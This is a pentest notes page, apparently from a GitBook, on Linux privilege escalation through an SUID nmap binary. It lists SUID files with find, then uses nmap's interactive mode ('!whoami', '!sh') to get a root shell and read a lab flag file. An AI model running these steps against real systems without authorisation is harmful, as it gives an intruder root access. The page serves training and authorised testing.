---
title: "SUID Nmap Abuse | Linux Privilege Escalation"
description: >-
  SUID (Nmap) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: id-card
layout:
  title:
    visible: true
---

# SUID nmap

## What It Is

SUID binaries execute with the privileges of their owner, often root. A vulnerable, outdated, or overly flexible SUID binary can read protected files, spawn a privileged shell, or execute attacker-controlled code. This specific page focuses on **SUID (Nmap)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
find / -perm -4000 -type f 2>/dev/null
```

## Examples
#### SUID File Discovery

We look for files with the SUID bit enabled using the following command:

```bash
find / -perm -4000 2>/dev/null
```

<figure><img src="../../.gitbook/assets/image (886).png" alt=""><figcaption></figcaption></figure>

#### Nmap Identification

Among the files listed we find **Nmap**.

#### Exploitation

Nmap can be used in interactive mode to execute commands as root. Here are the steps:

Launch Nmap in interactive mode :

```bash
nmap --interactive
```

Run commands like root, for example:

```bash
!whoami
```

It shows "root".

<figure><img src="../../.gitbook/assets/image (887).png" alt="" width="563"><figcaption></figcaption></figure>

Get a root shell :

```bash
!sh
```

Once in the root shell, access the **root file. txt** to recover the flag.

<figure><img src="../../.gitbook/assets/image (888).png" alt="" width="563"><figcaption></figcaption></figure>
